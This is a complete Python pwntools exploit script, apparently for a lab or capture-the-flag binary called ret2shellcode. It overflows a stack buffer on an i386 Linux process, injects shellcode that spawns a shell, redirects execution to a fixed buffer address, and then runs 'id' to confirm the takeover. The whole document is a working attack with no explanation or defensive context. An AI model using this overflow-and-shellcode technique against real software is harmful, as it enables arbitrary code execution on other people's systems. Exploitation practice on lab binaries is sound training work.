from pwn import *
context.update(arch="i386", os="linux", log_level="info")
BIN = "../bin/ret2shellcode"
OFFSET = 0x4c
BUF2 = 0x09000000
def main():
    p = process(BIN)
    p.recvuntil(b"data:")
    sc = asm(shellcraft.i386.linux.sh())
    log.info("shellcode %d bytes: %s", len(sc), sc.hex())
    payload = sc.ljust(OFFSET, b"A") + p32(BUF2)
    p.sendline(payload)
    p.recvuntil(b"buf2.")
    p.sendline(b"id; echo PWNED_RET2SHELLCODE; exit")
    print(p.recvall(timeout=3).decode("latin-1"))
if __name__ == "__main__":
    main()
